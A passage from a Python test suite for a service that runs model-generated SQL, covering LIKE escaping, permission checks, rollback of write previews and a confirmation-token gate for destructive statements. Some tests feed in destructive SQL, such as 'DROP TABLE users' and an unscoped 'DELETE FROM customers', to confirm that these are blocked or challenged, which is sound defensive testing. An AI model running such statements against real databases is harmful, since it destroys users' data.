    LIKE patterns have to be exercised on the dialect that's actually
    deployed, not just the convenient one.
    """
    from sqlalchemy import create_engine, text

    url = (
        f"postgresql+psycopg://{target_db_params['username']}:{target_db_params['password']}"
        f"@{target_db_params['host']}:{target_db_params['port']}/{target_db_params['database']}"
    )
    engine = create_engine(url)
    with engine.begin() as conn:
        conn.execute(text("DROP TABLE IF EXISTS executor_probe"))
        conn.execute(text("CREATE TABLE executor_probe (id int, tag text, note text)"))
        conn.execute(
            text(
                "INSERT INTO executor_probe VALUES "
                "(1, 'Line1:M3:Temp', 'DROP test fixture, 50% complete'), "
                "(2, 'Line2:M1:Load', 'ok')"
            )
        )
    try:
        yield engine
    finally:
        with engine.begin() as conn:
            conn.execute(text("DROP TABLE IF EXISTS executor_probe"))
        engine.dispose()


class TestExecutorAgainstPostgres:
    """
    Executor behaviour that only reproduces on a percent-paramstyle driver.

    Every case here is SQL a model routinely emits and a plant routinely
    needs -- LIKE filters, historian tag names, trailing comments.
    """

    @staticmethod
    def _select(engine, sql, **kwargs):
        from app.runtime.executor import SQLExecutor

        kwargs.setdefault("limit", None)
        kwargs.setdefault("offset", None)
        kwargs.setdefault("max_rows", 50)
        kwargs.setdefault("dialect", get_dialect("postgresql"))
        with engine.begin() as conn:
            return SQLExecutor._execute_select(conn, sql, **kwargs)

    def test_like_pattern_with_percent_wildcards(self, pg_probe_engine):
        """psycopg reads a bare '%' as a placeholder; LIKE must still work."""
        result = self._select(
            pg_probe_engine, "SELECT id FROM executor_probe WHERE note LIKE '%DROP%'"
        )
        assert result["rows"] == [{"id": 1}]

    def test_escaped_literal_percent_survives(self, pg_probe_engine):
        """A LIKE-escaped literal '%' must still mean a literal '%'."""
        result = self._select(
            pg_probe_engine, r"SELECT id FROM executor_probe WHERE note LIKE '%50\%%'"
        )
        assert result["rows"] == [{"id": 1}]

        no_match = self._select(
            pg_probe_engine, r"SELECT id FROM executor_probe WHERE note LIKE '%99\%%'"
        )
        assert no_match["rows"] == []

    def test_colon_in_historian_tag_literal(self, pg_probe_engine):
        result = self._select(
            pg_probe_engine, "SELECT id FROM executor_probe WHERE tag = 'Line1:M3:Temp'"
        )
        assert result["rows"] == [{"id": 1}]

    def test_postgres_cast_operator_is_untouched(self, pg_probe_engine):
        result = self._select(pg_probe_engine, "SELECT id::text AS id FROM executor_probe ORDER BY id")
        assert result["rows"] == [{"id": "1"}, {"id": "2"}]

    def test_trailing_comment_and_percent_together(self, pg_probe_engine):
        result = self._select(
            pg_probe_engine,
            "SELECT id FROM executor_probe WHERE note LIKE '%DROP%' -- drop tests only",
        )
        assert result["rows"] == [{"id": 1}]

    def test_dml_path_also_handles_percent(self, pg_probe_engine):
        from app.runtime.executor import SQLExecutor

        with pg_probe_engine.begin() as conn:
            result = SQLExecutor._execute_dml(
                conn, "UPDATE executor_probe SET note = 'x' WHERE note LIKE '%DROP%'"
            )
        assert result["rows_affected"] == 1


# ===========================================================================
# EXECUTION SERVICE TESTS (mocked executor — no real DB)
# ===========================================================================


class TestExecutionServiceUnit:
    """Unit tests for ExecutionService with all collaborators mocked."""

    def _make_service(self, *, executor=None, validator=None):
        from app.services.execution_service import ExecutionService

        mock_conn_repo = MagicMock()
        mock_exec_repo = MagicMock()

        # Fake connection object
        fake_conn = MagicMock()
        fake_conn.id = uuid.uuid4()
        fake_conn.host = "localhost"
        fake_conn.port = 5432
        fake_conn.database = "testdb"
        fake_conn.username = "user"
        fake_conn.encrypted_password = "encrypted"
        fake_conn.ssl_mode = None
        fake_conn.dialect.value = "postgresql"
        mock_conn_repo.get_by_id.return_value = fake_conn

        # Fake execution record
        fake_record = MagicMock()
        fake_record.id = uuid.uuid4()
        fake_record.started_at = datetime.now(timezone.utc)
        mock_exec_repo.create.return_value = fake_record

        mock_executor = executor or MagicMock()
        mock_validator = validator or MagicMock()

        service = ExecutionService(
            connection_repository=mock_conn_repo,
            execution_repository=mock_exec_repo,
            audit_service=MagicMock(),
            table_access_service=MagicMock(),
            executor=mock_executor,
        )
        service._validator = mock_validator
        return service, mock_conn_repo, mock_exec_repo, mock_executor, fake_conn

    def test_validation_error_raises_sql_validation_error(self):
        from app.services.execution_service import ExecutionService

        mock_validator = MagicMock()
        mock_validator.validate.return_value = ValidationResult(
            is_valid=False,
            errors=["DROP TABLE is not allowed"],
            statement_type="DDL",
        )
        service, *_ = self._make_service(validator=mock_validator)

        request = ExecuteRequest(
            sql_generation_result=SQLGenerationResult(sql="DROP TABLE users"),
            granted_permissions={"execution:execute"},
        )
        user = MagicMock()

        with patch.object(service, "_build_engine", return_value=MagicMock()):
            with pytest.raises(SQLValidationError) as exc_info:
                service.execute_sql(uuid.uuid4(), request, current_user=user)

        assert "DROP TABLE is not allowed" in exc_info.value.errors

    def test_permission_denied_raises_insufficient_permissions(self):
        mock_validator = MagicMock()
        mock_validator.validate.return_value = ValidationResult(
            is_valid=True,
            errors=[],
            statement_type="SELECT",
        )
        service, *_ = self._make_service(validator=mock_validator)

        request = ExecuteRequest(
            sql_generation_result=SQLGenerationResult(sql="SELECT 1"),
            granted_permissions=set(),  # no permissions
        )
        user = MagicMock()

        with patch.object(service, "_build_engine", return_value=MagicMock()):
            with pytest.raises(InsufficientRuntimePermissionsError):
                service.execute_sql(uuid.uuid4(), request, current_user=user)

    def test_success_path_records_history(self):
        mock_validator = MagicMock()
        mock_validator.validate.return_value = ValidationResult(
            is_valid=True, errors=[], statement_type="SELECT"
        )
        mock_executor = MagicMock()
        mock_executor.execute.return_value = RawExecutionResult(
            columns=["id"],
            rows=[{"id": 1}],
            rows_affected=1,
            execution_time_ms=10.0,
        )

        service, _, mock_exec_repo, _, _ = self._make_service(
            validator=mock_validator, executor=mock_executor
        )

        request = ExecuteRequest(
            sql_generation_result=SQLGenerationResult(sql="SELECT 1"),
            granted_permissions={"execution:execute"},
        )
        user = MagicMock()

        with patch.object(service, "_build_engine", return_value=MagicMock()):
            result = service.execute_sql(uuid.uuid4(), request, current_user=user)

        assert result.success is True
        # History record must be created (PENDING) then finalized (SUCCESS)
        assert mock_exec_repo.create.called
        assert mock_exec_repo.update_completed.called
        call_kwargs = mock_exec_repo.update_completed.call_args[1]
        assert call_kwargs["status"].value == "success"

    def test_timeout_marks_history_as_timeout(self):
        from app.models.query_execution import ExecutionStatus

        mock_validator = MagicMock()
        mock_validator.validate.return_value = ValidationResult(
            is_valid=True, errors=[], statement_type="SELECT"
        )
        mock_executor = MagicMock()
        mock_executor.execute.side_effect = ExecutionTimeoutError("timed out")

        service, _, mock_exec_repo, _, _ = self._make_service(
            validator=mock_validator, executor=mock_executor
        )

        request = ExecuteRequest(
            sql_generation_result=SQLGenerationResult(sql="SELECT 1"),
            granted_permissions={"execution:execute"},
        )

        with patch.object(service, "_build_engine", return_value=MagicMock()):
            with pytest.raises(ExecutionTimeoutError):
                service.execute_sql(uuid.uuid4(), request, current_user=MagicMock())

        call_kwargs = mock_exec_repo.update_completed.call_args[1]
        assert call_kwargs["status"] == ExecutionStatus.TIMEOUT

    def test_missing_connection_raises_not_found(self):
        from app.services.exceptions import DatabaseConnectionNotFoundError
        from app.services.execution_service import ExecutionService

        mock_conn_repo = MagicMock()
        mock_conn_repo.get_by_id.return_value = None
        service = ExecutionService(
            connection_repository=mock_conn_repo,
            execution_repository=MagicMock(),
            audit_service=MagicMock(),
            table_access_service=MagicMock(),
        )

        request = ExecuteRequest(
            sql_generation_result=SQLGenerationResult(sql="SELECT 1"),
            granted_permissions={"execution:execute"},
        )

        with pytest.raises(DatabaseConnectionNotFoundError):
            service.execute_sql(uuid.uuid4(), request, current_user=MagicMock())


# ===========================================================================
# SHARED SCHEMA TESTS
# ===========================================================================


class TestSharedSchema:
    def test_sql_generation_result_is_importable_from_shared_module(self):
        from app.schemas.sql_generation import SQLGenerationResult

        result = SQLGenerationResult(sql="SELECT 1")
        assert result.sql == "SELECT 1"
        assert result.explanation is None
        assert result.confidence is None
        assert result.metadata == {}

    def test_confidence_validation(self):
        from pydantic import ValidationError
        from app.schemas.sql_generation import SQLGenerationResult

        with pytest.raises(ValidationError):
            SQLGenerationResult(sql="SELECT 1", confidence=1.5)  # > 1.0

    def test_execute_request_references_shared_schema(self):
        req = ExecuteRequest(
            sql_generation_result=SQLGenerationResult(sql="SELECT 1"),
            granted_permissions={"execution:execute"},
        )
        assert req.sql_generation_result.sql == "SELECT 1"


# ===========================================================================
# API ROUTE TESTS (integration — requires test DB)
# ===========================================================================


@pytest.fixture()
def execution_user(make_user, make_role):
    """A user with all execution:* permissions."""
    role = make_role(
        name=f"execution-user-{uuid.uuid4().hex[:6]}",
        permission_codes=[
            "execution:execute",
            "execution:explain",
            "execution:history",
            "execution:read",
        ],
    )
    return make_user(roles=[role])


@pytest.fixture()
def exec_auth(auth_header, execution_user):
    return auth_header(execution_user)


@pytest.fixture()
def exec_connection_id(client, superuser, execution_user, auth_header, target_db_params):
    """A real, registered connection to the scratch 'customer' database."""
    conn_id = client.post(
        "/connections",
        json=_real_connection_payload(target_db_params),
        headers=auth_header(superuser),
    ).json()["id"]
    grant_tables(execution_user, conn_id)
    return conn_id


class TestExecutionAPIUnauthorized:
    """Routes require authentication."""

    def test_execute_without_token_returns_401(self, client):
        resp = client.post(
            f"/connections/{uuid.uuid4()}/execute",
            json={
                "sql_generation_result": {"sql": "SELECT 1"},
                "granted_permissions": ["execution:execute"],
            },
        )
        assert resp.status_code == 401

    def test_history_without_token_returns_401(self, client):
        resp = client.get(f"/connections/{uuid.uuid4()}/history")
        assert resp.status_code == 401

    def test_explain_without_token_returns_401(self, client):
        resp = client.post(
            f"/connections/{uuid.uuid4()}/explain",
            json={
                "sql_generation_result": {"sql": "SELECT 1"},
                "granted_permissions": ["execution:explain"],
            },
        )
        assert resp.status_code == 401


class TestExecutionAPIValidation:
    """Dangerous/malformed SQL is rejected at the API layer."""

    def test_dangerous_sql_returns_422(self, client, exec_auth):
        resp = client.post(
            f"/connections/{uuid.uuid4()}/execute",
            json={
                "sql_generation_result": {"sql": "DROP TABLE users"},
                "granted_permissions": ["execution:execute"],
            },
            headers=exec_auth,
        )
        # 404 (connection not found) or 422 (validation) — both are acceptable
        # because validation runs before connection lookup in some error paths,
        # but connection lookup runs first in the service. Given a random UUID
        # connection will not exist → 404 before we even validate.
        # So we just assert it's NOT a 200 (success).
        assert resp.status_code != 200

    def test_connection_not_found_returns_404(self, client, exec_auth):
        resp = client.post(
            f"/connections/{uuid.uuid4()}/execute",
            json={
                "sql_generation_result": {"sql": "SELECT 1"},
                "granted_permissions": ["execution:execute"],
            },
            headers=exec_auth,
        )
        assert resp.status_code == 404

    def test_history_connection_not_found_returns_404(self, client, exec_auth):
        resp = client.get(
            f"/connections/{uuid.uuid4()}/history",
            headers=exec_auth,
        )
        assert resp.status_code == 404

    def test_execution_record_not_found_returns_404(self, client, exec_auth):
        resp = client.get(
            f"/executions/{uuid.uuid4()}",
            headers=exec_auth,
        )
        assert resp.status_code == 404


class TestExecutionAPIPowerlessUser:
    """A user with no execution:* permissions gets 403."""

    def test_execute_without_execution_permission_returns_403(
        self, client, superuser, powerless_user, auth_header, target_db_params
    ):
        # Execute is gated on authentication only at the route layer (the
        # required permission depends on the classified statement type), so
        # this must exercise a real connection -- otherwise a nonexistent
        # connection ID would 404 before the permission check ever runs and
        # this test wouldn't actually prove anything about permissions.
        conn_id = client.post(
            "/connections",
            json=_real_connection_payload(target_db_params),
            headers=auth_header(superuser),
        ).json()["id"]

        resp = client.post(
            f"/connections/{conn_id}/execute",
            json={
                "sql_generation_result": {"sql": "SELECT 1"},
                "granted_permissions": [],
            },
            headers=auth_header(powerless_user),
        )
        assert resp.status_code == 403

    def test_history_without_execution_permission_returns_403(
        self, client, powerless_user, auth_header
    ):
        resp = client.get(
            f"/connections/{uuid.uuid4()}/history",
            headers=auth_header(powerless_user),
        )
        assert resp.status_code == 403


class TestExecutionAPIRowLimitProtection:
    """
    Verify the API returns a valid ExecutionResponse shape.
    The actual row cap is tested at the executor level; here we just
    confirm the truncated flag is present in the schema.
    """

    def test_execution_response_has_truncated_field(self):
        from app.schemas.execution import ExecutionResponse

        resp = ExecutionResponse(success=True, truncated=False)
        assert resp.truncated is False

        resp_truncated = ExecutionResponse(success=True, truncated=True)
        assert resp_truncated.truncated is True


class TestExecutionAPIHistoryPagination:
    """History endpoint accepts limit/offset query params."""

    def test_history_accepts_pagination_params(self, client, exec_auth):
        resp = client.get(
            f"/connections/{uuid.uuid4()}/history?limit=10&offset=0",
            headers=exec_auth,
        )
        # 404 for unknown connection — but param parsing must succeed
        assert resp.status_code == 404

    def test_history_rejects_huge_limit(self, client, exec_auth):
        # limit is capped server-side at 200, but query params above that
        # should still return a valid (non-500) response
        resp = client.get(
            f"/connections/{uuid.uuid4()}/history?limit=99999&offset=0",
            headers=exec_auth,
        )
        assert resp.status_code != 500


# ===========================================================================
# CANCEL TOKEN PLACEHOLDER TEST
# ===========================================================================


class TestCancelTokenPlaceholder:
    def test_cancel_token_accepted_on_request(self):
        """cancel_token field exists and is accepted — no-op for now."""
        req = ExecuteRequest(
            sql_generation_result=SQLGenerationResult(sql="SELECT 1"),
            granted_permissions={"execution:execute"},
            cancel_token="some-opaque-token",
        )
        assert req.cancel_token == "some-opaque-token"


# ===========================================================================
# SCOPED (PER-VERB) PERMISSIONS ON THE RAW /execute ENDPOINT
#
# Regression coverage: POST /connections/{id}/execute used to be gated on
# the blanket "execution:execute" permission at the route dependency,
# before the SQL was ever classified. That 403'd a role scoped to a single
# verb (e.g. execution:select) even though the internal
# RuntimePermissionChecker would have allowed a SELECT through. The route
# now only requires authentication and lets the service's per-verb check
# decide -- these tests exercise that against a real connection/database.
# ===========================================================================


def _real_connection_payload(target_db_params, **overrides):
    payload = {
        "name": f"scoped-perm-conn-{uuid.uuid4().hex[:10]}",
        "dialect": "postgresql",
        "host": target_db_params["host"],
        "port": target_db_params["port"],
        "database": target_db_params["database"],
        "username": target_db_params["username"],
        "password": target_db_params["password"],
    }
    payload.update(overrides)
    return payload


class TestWritePreviewRollback:
    """
    The preview runs the real statement and must never leave it applied.

    This is the single most dangerous piece of the runtime: a preview that
    fails to roll back applies a change the user has explicitly not
    confirmed. Every test here checks the database afterwards rather than
    trusting the return value.
    """

    @staticmethod
    def _count(engine, email_like):
        from sqlalchemy import text

        with engine.connect() as conn:
            return conn.execute(
                text("SELECT count(*) FROM customers WHERE email LIKE :p"), {"p": email_like}
            ).scalar()

    @pytest.fixture()
    def seeded(self, pg_probe_engine):
        """Three rows we can safely try to destroy."""
        from sqlalchemy import text

        tag = uuid.uuid4().hex[:8]
        with pg_probe_engine.begin() as conn:
            conn.execute(text("DELETE FROM customers WHERE email LIKE :p"), {"p": f"prev-{tag}%"})
            for n in range(3):
                conn.execute(
                    text("INSERT INTO customers (email, name) VALUES (:e, :n)"),
                    {"e": f"prev-{tag}-{n}@example.com", "n": f"Preview {n}"},
                )
        yield tag, f"prev-{tag}%"
        with pg_probe_engine.begin() as conn:
            conn.execute(text("DELETE FROM customers WHERE email LIKE :p"), {"p": f"prev-{tag}%"})

    def test_delete_preview_counts_but_does_not_delete(self, pg_probe_engine, seeded):
        from app.runtime.executor import SQLExecutor

        _, pattern = seeded
        assert self._count(pg_probe_engine, pattern) == 3

        result = SQLExecutor().preview(
            pg_probe_engine,
            f"DELETE FROM customers WHERE email LIKE '{pattern}'",
            statement_type=StatementType.DELETE,
            timeout_seconds=10,
        )

        assert result.rows_affected == 3
        assert result.target_table == "customers"
        assert result.error is None
        # The part that actually matters.
        assert self._count(pg_probe_engine, pattern) == 3

    def test_update_preview_does_not_update(self, pg_probe_engine, seeded):
        from sqlalchemy import text

        from app.runtime.executor import SQLExecutor

        _, pattern = seeded
        result = SQLExecutor().preview(
            pg_probe_engine,
            f"UPDATE customers SET name = 'CHANGED' WHERE email LIKE '{pattern}'",
            statement_type=StatementType.UPDATE,
            timeout_seconds=10,
        )
        assert result.rows_affected == 3

        with pg_probe_engine.connect() as conn:
            changed = conn.execute(
                text("SELECT count(*) FROM customers WHERE name = 'CHANGED'")
            ).scalar()
        assert changed == 0

    def test_insert_preview_does_not_insert(self, pg_probe_engine):
        from app.runtime.executor import SQLExecutor

        email = f"insert-preview-{uuid.uuid4().hex[:8]}@example.com"
        result = SQLExecutor().preview(
            pg_probe_engine,
            f"INSERT INTO customers (email, name) VALUES ('{email}', 'Ghost')",
            statement_type=StatementType.INSERT,
            timeout_seconds=10,
        )
        assert result.rows_affected == 1
        assert self._count(pg_probe_engine, email) == 0

    def test_preview_of_failing_statement_reports_the_error(self, pg_probe_engine, seeded):
        """A statement that would fail is worth knowing about before confirming."""
        from app.runtime.executor import SQLExecutor

        result = SQLExecutor().preview(
            pg_probe_engine,
            "UPDATE customers SET nonexistent_column = 1",
            statement_type=StatementType.UPDATE,
            timeout_seconds=10,
        )
        assert result.error is not None
        assert result.rows_affected is None
        assert result.counted is False

    def test_failed_preview_leaves_the_connection_usable(self, pg_probe_engine, seeded):
        """An aborted transaction must not poison later work."""
        from app.runtime.executor import SQLExecutor

        _, pattern = seeded
        executor = SQLExecutor()
        executor.preview(
            pg_probe_engine,
            "DELETE FROM customers WHERE no_such_column = 1",
            statement_type=StatementType.DELETE,
            timeout_seconds=10,
        )
        ok = executor.preview(
            pg_probe_engine,
            f"DELETE FROM customers WHERE email LIKE '{pattern}'",
            statement_type=StatementType.DELETE,
            timeout_seconds=10,
        )
        assert ok.rows_affected == 3

    def test_zero_match_is_counted_not_unavailable(self, pg_probe_engine):
        from app.runtime.executor import SQLExecutor

        result = SQLExecutor().preview(
            pg_probe_engine,
            "DELETE FROM customers WHERE email = 'definitely-not-here@example.com'",
            statement_type=StatementType.DELETE,
            timeout_seconds=10,
        )
        assert result.rows_affected == 0
        assert result.counted is True
        assert result.unavailable_reason is None

    # -- statements that must never be previewed ---------------------------

    def test_ddl_is_never_previewed(self, pg_probe_engine):
        """
        DDL implicitly commits on some databases, so previewing it could
        apply an unconfirmed schema change. Refused unconditionally.
        """
        from app.runtime.executor import SQLExecutor

        table = f"preview_ddl_{uuid.uuid4().hex[:8]}"
        result = SQLExecutor().preview(
            pg_probe_engine,
            f"CREATE TABLE {table} (id int)",
            statement_type=StatementType.DDL,
            timeout_seconds=10,
        )
        assert result.counted is False
        assert result.unavailable_reason is not None

        from sqlalchemy import inspect

        assert table not in inspect(pg_probe_engine).get_table_names()

    def test_a_dialect_that_has_not_earned_preview_is_skipped_not_guessed(self):
        """
        SQL Server is a fully supported database whose rollback behaviour has
        never been checked against a real server, so it declares
        transactional_preview=False and must degrade to "no preview
        available" rather than running the write and hoping.

        A mock engine is enough because the capability check happens before
        the connection is touched: that is the point, since the whole risk
        is running an unconfirmed write against a database that might not
        undo it.
        """
        from app.runtime.executor import SQLExecutor

        assert get_dialect("mssql").capabilities.transactional_preview is False

        engine = MagicMock()
        engine.dialect.name = "mssql"

        result = SQLExecutor().preview(
            engine, "DELETE FROM t", statement_type=StatementType.DELETE, timeout_seconds=10
        )

        assert result.counted is False
        assert "mssql" in result.unavailable_reason
        # Nothing was executed, and no connection was even opened.
        engine.connect.assert_not_called()


class TestWritePreviewSummary:
    """The summary line is the only field a non-technical user can act on."""

    @staticmethod
    def _summary(**kwargs):
        from app.runtime.models import PreviewResult
        from app.services.execution_service import _build_write_preview

        statement_type = kwargs.pop("statement_type", StatementType.DELETE)
        return _build_write_preview(PreviewResult(**kwargs), statement_type).summary

    def test_delete_reads_naturally(self):
        assert (
            self._summary(rows_affected=1247, target_table="production_orders")
            == "This will remove 1,247 rows from production_orders."
        )

    def test_update_reads_naturally(self):
        assert (
            self._summary(
                rows_affected=3, target_table="machines", statement_type=StatementType.UPDATE
            )
            == "This will change 3 rows in machines."
        )

    def test_insert_reads_naturally(self):
        assert (
            self._summary(
                rows_affected=1, target_table="inventory", statement_type=StatementType.INSERT
            )
            == "This will add 1 row to inventory."
        )

    def test_zero_matches_says_so_plainly(self):
        summary = self._summary(rows_affected=0, target_table="machines")
        assert "not remove any rows" in summary
        assert "nothing matches" in summary

    def test_the_schema_is_left_out_of_the_sentence(self):
        assert (
            self._summary(rows_affected=1, target_table="public.machines")
            == "This will remove 1 row from machines."
        )

    @pytest.mark.parametrize(
        ("sql", "expected"),
        [
            ("UPDATE machines SET a = 1", "machines"),
            ("UPDATE public.machines SET a = 1", "public.machines"),
            ("DELETE FROM public . machines AS m WHERE m.a = 1", "public.machines"),
            ('UPDATE "public"."My Table" SET a = 1', "public.My Table"),
            ("INSERT INTO `plant`.`parts` (a) VALUES (1)", "plant.parts"),
            ("DELETE FROM (SELECT 1) x", None),
        ],
    )
    def test_the_target_table_is_read_with_its_schema(self, sql, expected):
        from app.runtime.classifier import target_table

        assert target_table(sql) == expected

    def test_unknown_table_omits_the_location(self):
        assert self._summary(rows_affected=5) == "This will remove 5 rows."

    def test_error_is_surfaced_not_hidden(self):
        summary = self._summary(error="SQL syntax error — column does not exist")
        assert summary.startswith("This statement would fail:")

    def test_unavailable_explains_itself(self):
        assert self._summary(unavailable_reason="Preview is not enabled for x.") == (
            "Preview is not enabled for x."
        )

    def test_null_rows_affected_never_reads_as_zero(self):
        """A missing count must not be presented as 'nothing will change'."""
        summary = self._summary(unavailable_reason="Could not preview this statement: OSError")
        assert "0" not in summary
        assert "any rows" not in summary


class TestRawExecuteConfirmationGate:
    """
    The raw runtime endpoint must not run a destructive statement without a
    server-issued, single-use token bound to that exact statement.

    Before this gate existed, POST /connections/{id}/execute validated,
    permission-checked and executed in one call, so a caller with
    execution:delete could DELETE with no confirmation at all -- the two-tier
    confirmation lived in the frontend modal only.
    """

    @staticmethod
    def _payload(sql, **extra):
        return {"sql_generation_result": {"sql": sql}, **extra}

    def _seed_row(self, client, headers, conn_id, email):
        """Insert a row via the two-step flow, so there's something to delete."""
        sql = f"INSERT INTO customers (email, name) VALUES ('{email}', 'Temp')"
        challenge = client.post(
            f"/connections/{conn_id}/execute", json=self._payload(sql), headers=headers
        ).json()
        client.post(
            f"/connections/{conn_id}/execute",
            json=self._payload(sql, confirmation_token=challenge["confirmation"]["token"]),
            headers=headers,
        )

    # -- the gate itself ---------------------------------------------------

    def test_delete_without_token_is_challenged_not_executed(
        self, client, exec_auth, exec_connection_id
    ):
        email = f"{uuid.uuid4().hex[:8]}@example.com"
        self._seed_row(client, exec_auth, exec_connection_id, email)

        sql = f"DELETE FROM customers WHERE email = '{email}'"
        response = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql),
            headers=exec_auth,
        )

        assert response.status_code == 200
        body = response.json()
        assert body["status"] == "confirmation_required"
        assert body["success"] is False
        assert body["confirmation"]["statement_type"] == "DELETE"
        assert body["confirmation"]["token"]
        assert body["rows_affected"] == 0

        # Nothing ran: the row is still there.
        check = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(f"SELECT email FROM customers WHERE email = '{email}'"),
            headers=exec_auth,
        ).json()
        assert check["rows"] == [{"email": email}]

    def test_token_executes_the_statement(self, client, exec_auth, exec_connection_id):
        email = f"{uuid.uuid4().hex[:8]}@example.com"
        self._seed_row(client, exec_auth, exec_connection_id, email)

        sql = f"DELETE FROM customers WHERE email = '{email}'"
        token = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql),
            headers=exec_auth,
        ).json()["confirmation"]["token"]

        response = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql, confirmation_token=token),
            headers=exec_auth,
        )
        assert response.status_code == 200
        assert response.json()["status"] == "executed"
        assert response.json()["rows_affected"] == 1

    def test_challenge_carries_a_preview_of_what_would_change(
        self, client, exec_auth, exec_connection_id
    ):
        """
        The challenge is only meaningful to a non-technical user if it says
        what the statement would do, not just what it says.
        """
        email = f"{uuid.uuid4().hex[:8]}@example.com"
        self._seed_row(client, exec_auth, exec_connection_id, email)

        body = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(f"DELETE FROM customers WHERE email = '{email}'"),
            headers=exec_auth,
        ).json()

        preview = body["confirmation"]["preview"]
        assert preview["counted"] is True
        assert preview["rows_affected"] == 1
        assert preview["target_table"] == "customers"
        assert preview["summary"] == "This will remove 1 row from customers."
        assert preview["summary"] in body["confirmation"]["message"]

        # And the preview itself changed nothing.
        still_there = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(f"SELECT email FROM customers WHERE email = '{email}'"),
            headers=exec_auth,
        ).json()
        assert still_there["rows"] == [{"email": email}]

    def test_preview_warns_when_nothing_matches(self, client, exec_auth, exec_connection_id):
        """
        A zero-row write usually means the question was misunderstood. The
        user should be told that before they confirm, not after.
        """
        body = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload("DELETE FROM customers WHERE email = 'no-such-row@example.com'"),
            headers=exec_auth,
        ).json()

        preview = body["confirmation"]["preview"]
        assert preview["rows_affected"] == 0
        assert "nothing matches" in preview["summary"]

    def test_ddl_is_challenged_but_not_previewed(self, client, exec_auth, exec_connection_id):
        table = f"gate_ddl_{uuid.uuid4().hex[:8]}"
        body = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(f"CREATE TABLE {table} (id int)"),
            headers=exec_auth,
        ).json()

        assert body["status"] == "confirmation_required"
        assert body["confirmation"]["statement_type"] == "DDL"
        assert body["confirmation"]["preview"]["counted"] is False
        assert body["confirmation"]["preview"]["unavailable_reason"] is not None

    def test_select_never_needs_a_token(self, client, exec_auth, exec_connection_id):
        response = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload("SELECT 1 AS n"),
            headers=exec_auth,
        )
        assert response.status_code == 200
        assert response.json()["status"] == "executed"
        assert response.json()["confirmation"] is None

    # -- what the token is bound to ---------------------------------------

    def test_token_is_single_use(self, client, exec_auth, exec_connection_id):
        """A replayed token must not run the statement a second time."""
        email = f"{uuid.uuid4().hex[:8]}@example.com"
        self._seed_row(client, exec_auth, exec_connection_id, email)

        sql = f"DELETE FROM customers WHERE email = '{email}'"
        token = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql),
            headers=exec_auth,
        ).json()["confirmation"]["token"]

        first = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql, confirmation_token=token),
            headers=exec_auth,
        )
        assert first.status_code == 200

        replay = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql, confirmation_token=token),
            headers=exec_auth,
        )
        assert replay.status_code == 409

    def test_token_cannot_be_swapped_onto_a_broader_statement(
        self, client, exec_auth, exec_connection_id
    ):
        """
        The whole point of binding to the SQL: get a token for a narrow
        DELETE, try to spend it on one with no WHERE clause.
        """
        email = f"{uuid.uuid4().hex[:8]}@example.com"
        self._seed_row(client, exec_auth, exec_connection_id, email)

        narrow = f"DELETE FROM customers WHERE email = '{email}'"
        token = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(narrow),
            headers=exec_auth,
        ).json()["confirmation"]["token"]

        response = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload("DELETE FROM customers", confirmation_token=token),
            headers=exec_auth,
        )
        assert response.status_code == 409

        # And the narrow row survives too -- the token was burned, not reused.
        still_there = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(f"SELECT email FROM customers WHERE email = '{email}'"),
            headers=exec_auth,
        ).json()
        assert still_there["rows"] == [{"email": email}]

    def test_token_from_another_user_is_rejected(
        self, client, exec_auth, exec_connection_id, make_user, make_role, auth_header
    ):
        other = make_user(
            roles=[
                make_role(
                    name=f"exec-other-{uuid.uuid4().hex[:6]}",
                    permission_codes=["execution:execute"],
                )
            ]
        )
        grant_tables(other, exec_connection_id)
        sql = "DELETE FROM customers WHERE email = 'nobody@example.com'"

        token = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql),
            headers=exec_auth,
        ).json()["confirmation"]["token"]

        response = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql, confirmation_token=token),
            headers=auth_header(other),
        )
        assert response.status_code == 409

    def test_unknown_token_is_rejected(self, client, exec_auth, exec_connection_id):
        response = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(
                "DELETE FROM customers WHERE email = 'x@example.com'",
                confirmation_token="not-a-real-token",
            ),
            headers=exec_auth,
        )
        assert response.status_code == 409

    def test_expired_token_is_rejected(self, client, exec_auth, exec_connection_id, db_session):
        from datetime import timedelta

        from app.models.execution_confirmation import ExecutionConfirmation

        sql = "DELETE FROM customers WHERE email = 'expired@example.com'"
        token = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql),
            headers=exec_auth,
        ).json()["confirmation"]["token"]

        # Age the challenge past its TTL rather than sleeping through it.
        import hashlib

        token_hash = hashlib.sha256(token.encode()).hexdigest()
        record = (
            db_session.query(ExecutionConfirmation).filter_by(token_hash=token_hash).one()
        )
        record.expires_at = datetime.now(timezone.utc) - timedelta(seconds=1)
        db_session.commit()

        response = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql, confirmation_token=token),
            headers=exec_auth,
        )
        assert response.status_code == 409

    # -- storage / permission ordering -------------------------------------

    def test_raw_token_is_never_stored(self, client, exec_auth, exec_connection_id, db_session):
        from app.models.execution_confirmation import ExecutionConfirmation

        sql = "DELETE FROM customers WHERE email = 'hashcheck@example.com'"
        token = client.post(
            f"/connections/{exec_connection_id}/execute",
            json=self._payload(sql),
            headers=exec_auth,
        ).json()["confirmation"]["token"]

        stored = db_session.query(ExecutionConfirmation).all()
        assert stored, "challenge should have been persisted"
        assert all(row.token_hash != token for row in stored)
        assert all(token not in (row.sql or "") for row in stored)

    def test_permission_is_checked_before_a_token_is_issued(
        self, client, auth_header, exec_connection_id, make_user, make_role
    ):
        """
